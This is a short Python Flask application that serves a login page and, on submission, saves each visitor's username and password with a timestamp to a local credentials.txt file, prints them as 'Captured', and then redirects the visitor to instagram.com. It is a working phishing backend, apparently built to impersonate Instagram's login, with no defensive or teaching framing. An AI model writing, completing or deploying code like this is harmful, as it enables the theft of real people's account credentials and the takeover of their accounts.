from flask import Flask, request, redirect, render_template
import datetime

app = Flask(__name__)

@app.route('/')
def home():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']

    with open("credentials.txt", "a") as f:
        f.write(f"{datetime.datetime.now()} | {username} | {password}\n")

    print("Captured:", username, password)

   
    return redirect("https://instagram.com")

if __name__ == '__main__':
    app.run(debug=True)